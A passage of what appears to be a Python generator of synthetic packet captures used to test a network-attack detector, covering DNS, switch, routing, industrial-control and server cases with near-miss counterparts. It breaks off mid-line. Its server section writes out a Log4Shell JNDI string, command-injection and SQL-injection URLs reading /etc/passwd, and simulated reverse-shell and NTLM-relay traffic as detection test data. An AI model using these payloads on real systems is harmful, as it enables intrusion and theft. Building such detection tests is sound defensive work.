q(1, 'bank.example.com', opt=1, rcode=2, ro=ede(7, b'signature expired'))
case('dns-dnssec')
q(1, 'bank.example.com', rcode=2)
q(2, 'bank.example.com', cd=1, an=rec('bank.example.com', S))
case('dns-dnssec--only-without-checking')
q(1, 'bank.example.com', opt=1, rcode=2, ro=ede(22, b'no reachable authority'))
near('dns-dnssec--another-failure')
q(1, 'ads.example.net', an=rec('ads.example.net', '0.0.0.0'))
case('dns-block')
q(1, 'bad.example.net', opt=1, rcode=3, ro=ede(15, b'malware'))
case('dns-block--says-why')
q(1, 'typo.example.net', rcode=3)
near('dns-block--name-does-not-exist')
doh = lambda n: conv(1, 443, [(0, hel(n)), (1, shello()), (0, pad(200)), (1, pad(300))], s=E1)
doh('dns.google')
case('dns-doh')
doh('dns.example.com')
near('dns-doh--ordinary-site')
Z = lambda n: [rec('h%d.example.local' % k, '10.20.1.%d' % k) for k in range(n)]
q(1, 'example.local', 'AXFR', an=Z(9), tcp=1, s=S)
case('dns-axfr')
q(1, 'example.local', 'AXFR', rcode=5, tcp=1, s=S)
near('dns-axfr--refused')
big = lambda n: DNSRR(rrname='example.org', type='TXT', rdata=['x' * 250] * n, ttl=60)
[q(1 + k * 0.05, 'example.org', 'ALL', c=E1, s='203.0.113.53', an=big(5)) for k in range(50)]
case('dns-amp')
[q(1 + k * 0.05, 'example.org', 'TXT', c=E1, s='203.0.113.53', an=big(5)) for k in range(8)]
near('dns-amp--few-questions')
up = lambda t, rc: q(t, 'pc7.example.local', 'SOA', op=5, rcode=rc)
up(1, 5)
up(2, 5)
case('dns-upd')
up(1, 5)
up(1.2, 0)
near('dns-upd+dns-refused--refused-and-then-accepted-with-a-ticket')
[
    (q(1 + k * 0.2, 'x.example.org', c=N1, s=N2, silent=1), q(1.05 + k * 0.2, 'x.example.org', c=N2, s=N1, silent=1))
    for k in range(6)
]
case('dns-loop')
[
    (
        q(1 + k * 0.2, 'x%d.example.org' % k, c=C, s=N1, rt=0.05, an=rec('x%d.example.org' % k, E2)),
        q(1.01 + k * 0.2, 'x%d.example.org' % k, c=N1, s='203.0.113.53', an=rec('x%d.example.org' % k, E2)),
    )
    for k in range(6)
]
near('dns-loop--forwarding')
ext = lambda sp: [
    q(
        1 + k * 0.1,
        'n%d.example.org' % k,
        c=N1,
        s='203.0.113.%d' % (50 + k % 4),
        sp=sp,
        an=rec('n%d.example.org' % k, E2),
    )
    for k in range(50)
]
ext(53053)
case('dns-port')
ext(None)
near('dns-port--ports-that-vary')

# ---- switches ----
EAP = lambda t, s, d, c, i, ty=None, x=b'': put(
    t,
    Ether(src=s, dst=d, type=0x888E)
    / Raw(
        b'\2\0'
        + P2(4 + (0 if ty is None else 1 + len(x)))
        + bytes([c, i])
        + P2(4 + (0 if ty is None else 1 + len(x)))
        + (b'' if ty is None else bytes([ty]) + x)
    ),
)
SW, PC, PAE = '02:11:00:00:00:01', '02:42:c0:a8:0a:15', '01:80:c2:00:00:03'


def d1x(t, res):
    EAP(t, SW, PC, 1, 1, 1)
    EAP(t + 0.01, PC, PAE, 2, 1, 1, b'host/pc7.example.local')
    EAP(t + 0.02, SW, PC, 1, 2, 25, b'\x20')
    EAP(t + 0.03, PC, PAE, 2, 2, 25, b'\0')
    EAP(t + 0.1, SW, PC, res, 3)


d1x(1, 4)
d1x(5, 4)
case('dot1x-fail')
d1x(1, 4)
d1x(5, 3)
near('dot1x-fail+dot1x-none--second-try-works')
[EAP(1 + k * 5, SW, PAE, 1, 1, 1) for k in range(4)]
case('dot1x-none')
[put(1 + k * 5, Ether(src=PC, dst=PAE, type=0x888E) / Raw(b'\2\1\0\0')) for k in range(4)]
case('dot1x-none--switch-without-it')


def lac(t, sy, pt, st, ps='00:00:00:00:00:00', pp=0, pst=0):
    put(
        t,
        Ether(src=sy[:-2] + '%02x' % (0x80 + pt), dst='01:80:c2:00:00:02', type=0x8809)
        / Raw(
            b'\1\1'
            + b'\1\x14'
            + P2(32768)
            + mb(sy)
            + P2(1)
            + P2(32768)
            + P2(pt)
            + bytes([st])
            + b'\0' * 3
            + b'\2\x14'
            + P2(32768)
            + mb(ps)
            + P2(1)
            + P2(32768)
            + P2(pp)
            + bytes([pst])
            + b'\0' * 3
            + b'\3\x10'
            + b'\0' * 14
            + b'\0' * 52
        ),
    )


A1, B1, B2 = '02:aa:00:00:00:10', '02:bb:00:00:00:20', '02:bb:00:00:00:30'
[lac(1 + k, A1, 1, 0x45) for k in range(6)]
case('lacp-down')
lac(1, A1, 1, 0x45)
lac(2, A1, 1, 0x0D, B1, 1, 5)
[lac(3 + k, A1, 1, 0x3D, B1, 1, 0x3D) for k in range(5)]
[lac(3.5 + k, A1, 2, 0x3D, B1, 2, 0x3D) for k in range(5)]
near('lacp-down+lacp-split--two-ports-of-one-switch')
[(lac(1 + k, A1, 1, 0x3D, B1, 1, 0x3D), lac(1.5 + k, A1, 2, 0x3D, B2, 1, 0x3D)) for k in range(5)]
case('lacp-split')
ig = lambda t, s, ty, g, d=None: put(
    t,
    Ether(src=mac(s), dst='01:00:5e:%02x:%02x:%02x' % (ipb(d or g)[1] & 127, *ipb(d or g)[2:]))
    / IP(src=s, dst=d or g, ttl=1, options=[IPOption_Router_Alert()])
    / IG.IGMP(type=ty, gaddr=g, mrcode=100 if ty == 0x11 else 0),
)


def reps():
    [ig(5 + k * 60, '192.168.10.%d' % (31 + k % 3), 0x16, '239.10.0.%d' % (1 + k % 3)) for k in range(6)]


reps()
case('igmp-none', fin=400)
reps()
[ig(1 + k * 125, '192.168.10.1', 0x11, '0.0.0.0', '224.0.0.1') for k in range(3)]
near('igmp-none+igmp-multi--one-querier', fin=400)
Q = lambda t, s: ig(t, s, 0x11, '0.0.0.0', '224.0.0.1')
[(Q(1 + k * 60, '192.168.10.1'), Q(5 + k * 60, '192.168.10.4')) for k in range(3)]
case('igmp-multi', fin=200)
[Q(1 + k * 60, '192.168.10.4') for k in range(3)]
[Q(185 + k * 60, '192.168.10.1') for k in range(3)]
near('igmp-multi--another-took-over', fin=400)
tlv = lambda t, v: P2(t) + P2(4 + len(v)) + v


def snap(t, m, dst, pid, body, vlan=None):
    b = b'\xaa\xaa\3\0\0\x0c' + P2(pid) + body
    put(t, Raw(mb(dst) + mb(m) + (b'\x81\0' + P2(vlan) if vlan else b'') + P2(len(b)) + b))


def cdp(t, m, nm, nv, dx):
    snap(
        t,
        m,
        '01:00:0c:cc:cc:cc',
        0x2000,
        b'\2\xb4\0\0'
        + tlv(1, nm)
        + tlv(3, b'GigabitEthernet0/1')
        + tlv(6, b'cisco WS-C2960X-24TS-L')
        + tlv(10, P2(nv))
        + tlv(11, bytes([dx])),
    )


M1, M2 = '02:11:00:00:00:01', '02:22:00:00:00:01'
cdp(1, M1, b'SW1', 1, 1)
cdp(2, M2, b'SW2', 99, 1)
case('vlan-native')
cdp(1, M1, b'SW1', 1, 1)
cdp(2, M2, b'SW2', 1, 0)
case('link-duplex')
cdp(1, M1, b'SW1', 1, 1)
cdp(2, M2, b'SW2', 1, 1)
near('vlan-native+link-duplex--both-sides-equal')
pv = lambda t, m, v, tag=None: snap(
    t,
    m,
    '01:00:0c:cc:cc:cd',
    0x010B,
    b'\0\0\0\0\0'
    + P2(32768 + v)
    + mb(M1)
    + P4(0)
    + P2(32768 + v)
    + mb(M1)
    + b'\x80\1\0\0\x14\0\2\0\x0f\0'
    + b'\0'
    + P2(0)
    + P2(2)
    + P2(v),
    tag,
)
[pv(1 + k * 2, M1, 10, 20) for k in range(3)]
case('vlan-native--spanning-tree')
[(pv(1 + k * 2, M1, 10, 10), pv(1.1 + k * 2, M1, 20, 20), pv(1.2 + k * 2, M1, 1)) for k in range(3)]
near('vlan-native+stp-root--one-tree-for-each-vlan')
qq = lambda t, a, b, o=10, i=20: put(
    t,
    Ether(src=mac(a), dst=mac(b))
    / Dot1Q(vlan=o)
    / Dot1Q(vlan=i)
    / IP(src=a, dst=b)
    / ICMP(type=8 if a == C else 0, id=3, seq=int(t))
    / Raw(b'a' * 20),
)
web(1, '/', 200)
[qq(2 + k, C, '192.168.20.9') for k in range(3)]
end(9)
end(15)
end(20)
case('vlan-hop')
web(1, '/', 200)
[(qq(2 + k, C, '192.168.20.9'), qq(2.01 + k, '192.168.20.9', C)) for k in range(3)]
end(9)
end(15)
near('vlan-hop--double-tag-that-comes-back')
va = lambda t, v, s, d, m=None: put(
    t, Ether(src=m or mac(s), dst=B) / Dot1Q(vlan=v) / ARP(op=1, hwsrc=m or mac(s), psrc=s, pdst=d)
)
for k in range(4):
    va(1 + k, 10, '192.168.10.%d' % (21 + k), '192.168.10.1')
    va(1.0008 + k, 20, '192.168.10.%d' % (21 + k), '192.168.10.1')
case('vlan-leak')
[
    (
        va(1 + k, 10, '192.168.10.%d' % (21 + k), '192.168.10.1'),
        va(1.0008 + k, 20, '192.168.20.%d' % (21 + k), '192.168.20.1'),
    )
    for k in range(4)
]
near('vlan-leak--each-vlan-with-its-own')
dt = lambda st: snap(
    1,
    M1,
    '01:00:0c:cc:cc:cc',
    0x2004,
    b'\1' + tlv(1, b'\0' * 32) + tlv(2, bytes([st])) + tlv(3, b'\xa5') + tlv(4, mb(M1)),
)
dt(3)
case('dtp-on')
dt(2)
near('dtp-on--turned-off')
cw = lambda t, a, b, ty: udp(
    t, a, b, 5246 if b == S else 5246, 5246, b'\0\x10\2\0\0\0\0\0' + P4(ty) + b'\1' + P2(9) + b'\0' + b'\0' * 6
)
[
    udp(1 + k * 5, '192.168.10.60', S, 45000, 5246, b'\0\x10\2\0\0\0\0\0' + P4(1) + b'\1' + P2(9) + b'\0' + b'\0' * 6)
    for k in range(4)
]
case('capwap-none')
udp(1, '192.168.10.60', S, 45000, 5246, b'\0\x10\2\0\0\0\0\0' + P4(1) + b'\1' + P2(9) + b'\0' + b'\0' * 6)
udp(1.01, S, '192.168.10.60', 5246, 45000, b'\0\x10\2\0\0\0\0\0' + P4(2) + b'\1' + P2(9) + b'\0' + b'\0' * 6)
near('capwap-none--controller-answers')

# ---- routers ----
R1, R2 = '192.168.10.2', '192.168.10.3'
mc = lambda t, s, d, proto, b, ttl=1: put(
    t, Ether(src=mac(s), dst='01:00:5e:00:00:%02x' % ipb(d)[3]) / IP(src=s, dst=d, proto=proto, ttl=ttl) / Raw(b)
)
vr = lambda t, s, v, pw=b'': mc(
    t,
    s,
    '224.0.0.18',
    112,
    b'\x21\x0a\x64\1' + (b'\1' if pw else b'\0') + b'\1\0\0' + ipb(v) + (pw + b'\0' * 8)[:8],
    255,
)
hs = lambda t, s, v, st=16, pw=b'\0' * 8: put(
    t,
    Ether(src=mac(s), dst='01:00:5e:00:00:02')
    / IP(src=s, dst='224.0.0.2', ttl=1)
    / UDP(sport=1985, dport=1985)
    / Raw(b'\0\0' + bytes([st]) + b'\3\x0a\x64\1\0' + pw + ipb(v)),
)
[(vr(1 + k * 2, R1, '192.168.10.1'), vr(2 + k * 2, R2, '192.168.10.254')) for k in range(3)]
case('fhrp-mis')
[(hs(1 + k * 3, R1, '192.168.10.1'), hs(1.5 + k * 3, R2, '192.168.10.1', 8)) for k in range(3)]
near('fhrp-mis+route-clear+fhrp--active-and-standby')
hs(1, R1, '192.168.10.1', pw=b'cisco\0\0\0')
case('route-clear--hsrp')


def osp(t, s, ty=1, nb=(), area='0.0.0.0', rid=None, au=0, pw=b'\0' * 8, mtu=1500, m=None):
    b = (
        b'\xff\xff\xff\0' + P2(10) + b'\2\1' + P4(40) + b'\0' * 8 + b''.join(map(ipb, nb))
        if ty == 1
        else P2(mtu) + b'\2\7' + P4(77)
    )
    put(
        t,
        Ether(src=m or mac(s), dst='01:00:5e:00:00:05')
        / IP(src=s, dst='224.0.0.5', proto=89, ttl=1)
        / Raw(b'\2' + bytes([ty]) + P2(24 + len(b)) + ipb(rid or s) + ipb(area) + b'\0\0' + P2(au) + pw + b),
    )


both = lambda n=6, **k: [(osp(1 + i * 10, R1, nb=[R2], **k), osp(4 + i * 10, R2, nb=[R1], **k)) for i in range(n)]
both(3)
osp(35, R1, 2, mtu=1500)
osp(36, R2, 2, mtu=1400)
case('ospf-mtu', fin=40)
both(3)
osp(35, R1, 2)
osp(36, R2, 2)
near('ospf-mtu+ospf-mis+ospf-auth+ospf-rid+ospf-oneway+ospf-flap--neighbors-in-peace', fin=40)
[(osp(1 + k * 10, R1, rid='10.0.0.1'), osp(4 + k * 10, R2, rid='10.0.0.1')) for k in range(3)]
case('ospf-rid', fin=40)
[(osp(1 + k * 10, R1, rid='10.0.0.1'), osp(1.0001 + k * 10, R1, rid='10.0.0.1')) for k in range(3)]
near('ospf-rid--the-same-router-twice', fin=40)
[(osp(1 + k * 10, R1), osp(4 + k * 10, R2, au=2, pw=b'\0\0\1\x10\0\0\0\1')) for k in range(3)]
case('ospf-auth', fin=40)
[(osp(1 + k * 10, R1, au=1, pw=b'synth-01'), osp(4 + k * 10, R2, au=1, pw=b'synth-02')) for k in range(3)]
case('ospf-auth--two-passwords', fin=40)
both(3, au=1, pw=b'synth-01')
case('route-clear', fin=40)
both(3, au=2, pw=b'\0\0\1\x10\0\0\0\1')
near('route-clear+ospf-auth--md5-on-both', fin=40)
[(osp(1 + k * 10, R1, nb=[R2]), osp(4 + k * 10, R2)) for k in range(6)]
case('ospf-oneway', fin=70)
osp(1, R1)
osp(4, R2)
[(osp(11 + k * 10, R1, nb=[R2]), osp(14 + k * 10, R2, nb=[R1])) for k in range(5)]
near('ospf-oneway--just-starting', fin=70)
[osp(1 + k * 10, R1, nb=[R2] if k not in (2, 5) else []) for k in range(8)]
case('ospf-flap', fin=90)
[osp(1 + k * 10, R1, nb=[R2] if k < 4 else []) for k in range(8)]
near('ospf-flap--left-once', fin=90)


def eig(t, s, asn=100, k=(1, 0, 1, 0, 0), op=5):
    mc(
        t,
        s,
        '224.0.0.10',
        88,
        (lambda p: p[:2] + P2(checksum(p)) + p[4:])(
            b'\2'
            + bytes([op])
            + b'\0\0'
            + b'\0' * 4
            + (P4(9) if op != 5 else P4(0))
            + P4(0)
            + P2(0)
            + P2(asn)
            + (
                P2(1) + P2(12) + bytes(k) + b'\0' + P2(15)
                if op == 5
                else P2(0x102) + P2(28) + b'\0' * 4 + b'\0' * 16 + b'\x18\x0a\x14\1'
            )
        ),
    )


[(eig(1 + k * 5, R1), eig(2 + k * 5, R2, k=(1, 1, 1, 0, 0))) for k in range(3)]
case('eigrp-mis')
[(eig(1 + k * 5, R1), eig(2 + k * 5, R2, 200)) for k in range(3)]
case('eigrp-mis--as')
[(eig(1 + k * 5, R1), eig(2 + k * 5, R2)) for k in range(3)]
eig(20, R2, k=(255,) * 5)
near('eigrp-mis+eigrp-sia--equal-and-a-farewell')
eig(1, R1)
eig(2, R1, op=10)
case('eigrp-sia')
IA = '02:11:00:00:01:01', '02:22:00:00:01:01'


def isi(t, n, ty=15, area=b'\x49\0\1', nb=(), au=None, size=0, sys=None, m=None):
    v = lambda a, b: bytes([a, len(b)]) + b
    x = (
        v(1, bytes([len(area)]) + area)
        + v(132, ipb((R1, R2)[n]))
        + (v(6, b''.join(map(mb, nb))) if nb else b'')
        + (v(10, bytes([au]) + b'\7' * 16) if au else b'')
    )
    sid = sys or bytes([0x19, 0x21, 0x68, 1, 0, n + 1])
    h = lambda l: (
        b'\x83\x1b\1\0'
        + bytes([ty])
        + b'\1\0\0'
        + bytes([1 if ty == 15 else 2])
        + sid
        + P2(30)
        + P2(l)
        + b'\x40'
        + sid
        + b'\1'
    )
    if size:
        left = size - 27 - len(x)
        while left >= 2:
            k = min(255, left - 2)
            x += v(8, b'\0' * k)
            left -= k + 2
    b = b'\xfe\xfe\3' + h(27 + len(x)) + x
    put(t, Raw(mb('01:80:c2:00:00:1%d' % (4 if ty == 15 else 5)) + mb(m or IA[n]) + P2(len(b)) + b))


seen = lambda **k: [(isi(1 + i * 5, 0, nb=[IA[1]], **k), isi(3 + i * 5, 1, nb=[IA[0]], **k)) for i in range(5)]
[(isi(1 + k * 5, 0), isi(3 + k * 5, 1, area=b'\x49\0\2')) for k in range(3)]
case('isis-mis')
[(isi(1 + k * 5, 0), isi(3 + k * 5, 1, ty=16)) for k in range(3)]
case('isis-mis--level')
[(isi(1 + k * 5, 0, size=1497), isi(3 + k * 5, 1, size=1397)) for k in range(3)]
case('isis-mtu')
[(isi(1 + k * 5, 0), isi(3 + k * 5, 1, au=54)) for k in range(3)]
case('isis-auth')
[(isi(1 + k * 5, 0, nb=[IA[1]]), isi(3 + k * 5, 1)) for k in range(5)]
case('isis-oneway')
[(isi(1 + k * 5, 0, sys=b'\1\2\3\4\5\6'), isi(3 + k * 5, 1, sys=b'\1\2\3\4\5\6')) for k in range(3)]
case('isis-dup')
seen(size=1497)
near('isis-mis+isis-mtu+isis-auth+isis-oneway+isis-dup+isis-over--neighbors-in-peace')
seen(au=54)
near('isis-auth+route-clear--md5-on-both')
[
    (isi(1 + k * 5, 0, ty=16, area=b'\x49\0\1', nb=[IA[1]]), isi(3 + k * 5, 1, ty=16, area=b'\x49\0\2', nb=[IA[0]]))
    for k in range(5)
]
near('isis-mis--level-2-joins-areas')
lsp = lambda t, over: (lambda x: put(t, Raw(mb('01:80:c2:00:00:15') + mb(IA[0]) + P2(len(x) + 3) + b'\xfe\xfe\3' + x)))(
    b'\x83\x1b\1\0\x14\1\0\0'
    + P2(27 + 5)
    + P2(1199)
    + b'\x19\x21\x68\1\0\1\0\0'
    + P4(7)
    + b'\0\0'
    + bytes([7 if over else 3])
    + b'\1\3\2\x49\1'
)
lsp(1, 1)
case('isis-over')
lsp(1, 0)
near('isis-over--normal')
G1, G2 = '10.0.0.1', '10.0.0.2'
MD = ('MD5' if 0 else 19, b'\7' * 16)


def syn(by, ans=0, n=4):
    for k in range(n):
        f = Tcp(1 + k * 3, G1, G2, 179)
        f.o = OPT + [(19, b'\7' * 16)] if by[0] else OPT
        f.raw(0, 'S')
        (
            setattr(f, 'o', OPT + [(19, b'\7' * 16)] if by[1] else OPT),
            f.q.__setitem__(0, f.q[0] + 1),
            f.raw(1, 'SA', t=f.t + 0.001),
        ) if ans else None


syn((1, 0))
case('bgp-md5')
syn((1, 0), 1)
case('bgp-md5--other-side-without')
syn((0, 0))
near('bgp-md5--router-off')
bm = lambda t, b: b'\xff' * 16 + P2(len(b) + 19) + bytes([t]) + b
op4 = lambda a: bm(1, b'\4' + P2(a if a < 65536 else 23456) + b'\0\xb4\x0a\0\0\1\x08\2\6\x41\4' + P4(a))
upd = lambda path, nets: (lambda a: bm(2, b'\0\0' + P2(len(a)) + a + b''.join(bytes([24]) + ipb(n)[:3] for n in nets)))(
    b'\x40\1\1\0\x40\2' + bytes([2 + 4 * len(path), 2, len(path)]) + b''.join(map(P4, path)) + b'\x40\3\4\x0a\0\0\1'
)
bg = lambda t, a, b, msgs, c=G1, s=G2: conv(
    t, 179, [(0, op4(a)), (1, op4(b)), (0, bm(4, b'')), (1, bm(4, b''))] + msgs, c, s, 0
)
bg(1, 65001, 65010, [(1, upd([65010, 65020, 65001], ['198.51.100.0', '203.0.113.0']))])
case('bgp-loop')
bg(1, 65001, 65010, [(1, upd([65010, 65020], ['198.51.100.0']))])
near('bgp-loop+bgp-origin--normal-route')
bg(1, 65001, 65010, [(1, upd([65010, 65020], ['198.51.100.0']))])
bg(3, 65001, 65030, [(1, upd([65030, 65040], ['198.51.100.0']))], s='10.0.0.6')
case('bgp-origin')
bg(1, 65001, 65010, [(1, upd([65010, 65020], ['198.51.100.0']))])
bg(3, 65001, 65030, [(1, upd([65030, 65020], ['198.51.100.0']))], s='10.0.0.6')
near('bgp-origin--two-paths-one-origin')

# ---- plant floor ----
en = lambda cmd, b=b'', st=0: L2(cmd) + L2(len(b)) + L4(7) + L4(st) + b'\0' * 8 + L4(0) + b
cip = lambda b: en(0x6F, L4(0) + L2(5) + L2(2) + L2(0) + L2(0) + L2(0xB2) + L2(len(b)) + b)
conv(
    1,
    44818,
    [
        (0, en(0x65, b'\1\0\0\0')),
        (1, en(0x65, b'\1\0\0\0')),
        (0, cip(b'\x4c\2\x20\x6b\x24\1')),
        (1, cip(b'\xcc\0\5\0')),
    ],
)
case('ot-enip')
conv(
    1,
    44818,
    [
        (0, en(0x65, b'\1\0\0\0')),
        (1, en(0x65, b'\1\0\0\0')),
        (0, cip(b'\x4c\2\x20\x6b\x24\1')),
        (1, cip(b'\xcc\0\0\0\xc4\0\1\0\0\0')),
    ],
)
near('ot-enip+ot-write+ot-stop--reading')
conv(
    1,
    44818,
    [(0, en(0x65, b'\1\0\0\0')), (1, en(0x65, b'\1\0\0\0')), (0, cip(b'\7\2\x20\x8e\x24\1')), (1, cip(b'\x87\0\0\0'))],
)
case('ot-stop')
i4 = lambda ty, ct, v: b'\x68\x0e\0\0\0\0' + bytes([ty, 1, ct, 0, 1, 0, 1, 0, 0, v])
go = [(0, b'\x68\4\7\0\0\0'), (1, b'\x68\4\x0b\0\0\0')]
conv(1, 2404, go + [(0, i4(45, 6, 1)), (1, i4(45, 0x47, 1))])
case('ot-iec104')
conv(1, 2404, go + [(0, i4(100, 6, 20)), (1, i4(100, 7, 20)), (1, i4(1, 20, 1)), (1, i4(100, 10, 20))])
near('ot-iec104+ot-write+ot-stop--general-question')
s_ = lambda x: L4(len(x)) + x
ua = lambda ty, b: ty + L4(8 + len(b)) + b
opn = lambda p: ua(
    b'OPNF',
    L4(3)
    + s_(b'http://opcfoundation.org/UA/SecurityPolicy#' + p)
    + b'\xff' * 8
    + L4(1)
    + L4(1)
    + b'\1\0'
    + L2(446)
    + b'\0' * 40,
)
msg = lambda i, b=b'\0' * 40: ua(b'MSGF', L4(3) + L4(1) + L4(2) + L4(2) + b'\1\0' + L2(i) + b)
hi = [
    (0, ua(b'HELF', L4(0) + L4(65535) * 2 + L4(0) * 2 + s_(b'opc.tcp://plc:4840'))),
    (1, ua(b'ACKF', L4(0) + L4(65535) * 2 + L4(0) * 2)),
]
conv(1, 4840, hi + [(0, opn(b'Basic256Sha256')), (1, ua(b'ERRF', L4(0x80130000) + s_(b'not trusted')))])
case('ot-opcua')
conv(1, 4840, hi + [(0, opn(b'None')), (1, opn(b'None')), (0, msg(461)), (1, msg(464))])
case('opcua-none')
conv(1, 4840, hi + [(0, opn(b'None')), (1, opn(b'None')), (0, msg(428)), (1, msg(431))])
conv(
    3, 4840, hi + [(0, opn(b'Basic256Sha256')), (1, opn(b'Basic256Sha256')), (0, ua(b'MSGF', L4(3) + L4(1) + rnd(90)))]
)
near('opcua-none+ot-opcua--only-asks-for-the-list-of-policies')


def pni(t, m, name, to=PC, vlan0=0):
    b = (
        b'\5\1'
        + P4(9)
        + P2(0)
        + (lambda x: P2(len(x)) + x)(
            (lambda n: b'\2\2' + P2(2 + len(n)) + b'\0\0' + n + (b'\0' if len(n) % 2 else b''))(name)
            + b'\1\2'
            + P2(14)
            + b'\0\1'
            + ipb('192.168.10.70')
            + b'\xff\xff\xff\0'
            + ipb('192.168.10.1')
        )
    )
    put(t, Ether(src=m, dst=to, type=0x8892) / Raw(P2(0xFEFF) + b + b'\0' * 20))


pni(1, '00:1b:1b:00:00:01', b'conveyor-1')
pni(1.1, '00:1b:1b:00:00:02', b'conveyor-1')
case('pn-name')
pni(1, '00:1b:1b:00:00:01', b'conveyor-1')
pni(1.1, '00:1b:1b:00:00:02', b'conveyor-2')
pni(3, '00:1b:1b:00:00:01', b'conveyor-1')
near('pn-name--two-names')
io = lambda st: [
    put(
        1 + k * 0.01,
        Ether(src='00:1b:1b:00:00:01', dst='00:1b:1b:00:00:09', type=0x8892)
        / Raw(P2(0x8001) + b'\x80' * 40 + P2(k * 32) + bytes([st, 0])),
    )
    for k in range(20)
]
io(0x25)
case('pn-stop')
io(0x35)
near('pn-stop--running')

# ---- servers of Windows and Linux ----
LOG4 = '${jndi:ldap://198.51.100.77:1389/a}'
idc = b'uid=33(www-data) gid=33(www-data) groups=33(www-data)\n'
UB = 'archive.ubuntu.com'


def lost(t, c, s, port, n=3):
    f = Tcp(t, c, s, port)
    [f.raw(0, 'S', t=t + k * (k + 1) / 2) for k in range(n)]


web(1, '/login', c=E2, ua=LOG4)
conv(1.3, 1389, [(0, b'\x30\x0c\2\1\1\x60\7\2\1\3\4\0\x80\0'), (1, b'\x30\x0c\2\1\1\x61\7\x0a\1\0\4\0\4\0')], c=S, s=E1)
case('web-hit')
web(1, '/ping?h=1;id', c=E2, body=idc)
case('web-hit--output')
web(1, '/cgi-bin/x?c=;cat+/etc/passwd', c=E2)
conv(2, 4444, [(1, b'\0\1\2\3' * 20)], c=S, s=E2)
case('web-hit--calls-the-attacker')
[web(1 + k * 20, '/health', body=b'up') for k in range(4)]
web(70, '/p?id=1+union+select+1', c=E2)
conv(73, 443, [(0, pad(300)), (1, pad(900))], c=S, s=E3)
case('web-hit--calls-a-stranger', fin=90)
[conv(1 + k * 20, 443, [(0, pad(300)), (1, pad(900))], c=S, s=E3) for k in range(5)]
web(70, '/login', 403, c=E2, ua=LOG4)
near('web-hit--refused-and-the-usual-calls', fin=100)
web(
    1,
    '/docs/id.html',
    body=b'<html><body><h1>The id command</h1>'
    + b'It prints text. ' * 30
    + b'uid=1000(ana) gid=1000(ana)</body></html>',
)
near('web-hit+rev-shell--manual-page')
sh = lambda t, out, c=S, s=E1, port=4444: conv(t, port, out, c, s, 0)
sh(1, [(1, b'id\n'), (0, b'uid=0(root) gid=0(root) groups=0(root)\n')])
case('rev-shell')
sh(
    1,
    [
        (
            0,
            b'Microsoft Windows [Version 10.0.20348.2227]\r\n(c) Microsoft Corporation. All rights reserved.\r\n\r\nC:\\Windows\\system32>',
        ),
        (1, b'whoami\r\n'),
        (0, b'whoami\r\nnt authority\\system\r\n\r\nC:\\Windows\\system32>'),
    ],
    port=443,
)
case('rev-shell--windows')
sh(1, [(0, b'www-data@web1:/var/www$ '), (1, b'ls\n'), (0, b'ls\r\nindex.php\r\nwww-data@web1:/var/www$ ')])
case('rev-shell--prompt')
sh(1, [(1, b'i'), (1, b'd'), (1, b'\n')] + [(0, bytes([x])) for x in b'uid=0(root) gid=0(root)\n'])
case('rev-shell--letter-by-letter')
conv(1, 4444, [(0, b'id\n'), (1, b'uid=0(root) gid=0(root) groups=0(root)\n')])
case('rev-shell--open-port')
conv(
    1,
    23,
    [
        (1, b'\r\nana@host1:~$ '),
        (0, b'ls\r\n'),
        (1, b'ls\r\na\r\nana@host1:~$ '),
        (0, b'id\r\n'),
        (1, b'uid=0(root) gid=0(root)\r\nana@host1:~$ '),
    ],
)
near('rev-shell--telnet')
conv(1, 4000, [(0, b'STATUS a@b\n'), (1, b'OK price > 10\nuser@host 5\n'), (0, b'NEXT\n'), (1, b'OK 20$\n')])
near('rev-shell--text-protocol')
tryp = lambda t, port, c=C, s=S: conv(
    t, port, [(1, rnd(40)), (0, rnd(120)), (1, rnd(120)), (0, rnd(60)), (1, rnd(40))], c, s
)


def stay(t, port, c=C, s=S):
    f = conv(t, port, [(1, rnd(40)), (0, rnd(900)), (1, rnd(900))], c, s, 0)
    [(setattr(f, 't', t + k * 3), f.send(1, rnd(1200)), setattr(f, 't', f.t + 0.01), f.ackit(0)) for k in range(1, 16)]
    f.close()


[tryp(1 + k * 2, 22) for k in range(12)]
stay(30, 22)
case('login-won', fin=90)
[tryp(1 + k * 2, 3389, E2) for k in range(14)]
stay(33, 3389, E2)
case('login-won--rdp', fin=90)
[
    conv(1 + k * 0.5, 445, nego(3) + [(0, setup(0)[0][1]), (1, sm(1, 1, b'\x09\0\0\0\0\0\0\0', 0xC000006D))])
    for k in range(12)
]
conv(9, 445, nego(3) + setup(0))
case('login-won--smb')
[tryp(1 + k * 2, 22) for k in range(3)]
stay(10, 22)
near('login-won--three-mistakes', fin=70)
[tryp(1 + k * 2, 22) for k in range(20)]
near('login-won--many-short-jobs', fin=60)
[tryp(1 + k * 2, 22) for k in range(12)]
stay(30, 22, c='192.168.10.50')
near('login-won--session-of-another-host', fin=90)
ch = lambda n: (
    b'NTLMSSP\0\2\0\0\0'
    + L2(0) * 2
    + L4(56)
    + b'\5\2\x89\xa2'
    + n
    + b'\0' * 8
    + L2(0) * 2
    + L4(56)
    + b'\x0a\0\x7c\x4f\0\0\0\x0f'
)
chs = lambda n: [
    (0, sm(1, 0, b'\x19\0\0\1' + b'\0' * 8 + L2(88) + L2(40) + b'\0' * 8 + b'NTLMSSP\0\1\0\0\0' + b'\0' * 28)),
    (1, sm(1, 1, L2(9) + L2(0) + L2(72) + L2(len(ch(n))) + ch(n), 0xC0000016)),
]
import base64

hch = lambda n: rr('/certsrv/', 401, 'WWW-Authenticate: NTLM %s\r\n' % base64.b64encode(ch(n)).decode())
N8, M8 = bytes(range(17, 25)), bytes(range(33, 41))
MID = '192.168.10.66'
conv(1, 445, nego(1) + chs(N8), c=MID, s=S)
conv(1.1, 445, nego(1) + chs(N8), c=C, s=MID)
case('ntlm-relay')
conv(1, 80, hch(N8), c=MID, s=S)
conv(1.1, 445, nego(1) + chs(N8), c=C, s=MID)
case('ntlm-relay--to-a-site')
conv(1, 445, nego(1) + chs(N8), c=MID, s=S)
conv(1.1, 445, nego(1) + chs(M8), c=C, s=MID)
near('ntlm-relay--two-logins')
conv(1, 80, hch(N8), c=MID, s=S)
conv(1.1, 80, hch(N8), c=C, s=MID)
near('ntlm-relay--web-proxy')
conv(1, 445, nego(3) + chs(N8), c=C, s=S)
conv(1.0002, 445, nego(3) + chs(N8), c='203.0.113.5', s=S)
near('ntlm-relay--both-sides-of-the-nat')
dcom(1, 'winreg', [2, 15, 20, 20])
case('reg-save')
dcom(1, 'winreg', [2, 15, 31])
case('reg-save--ex')
dcom(1, 'winreg', [2, 15, 17, 17, 5])
near('reg-save--only-reads')
acc = lambda n: (
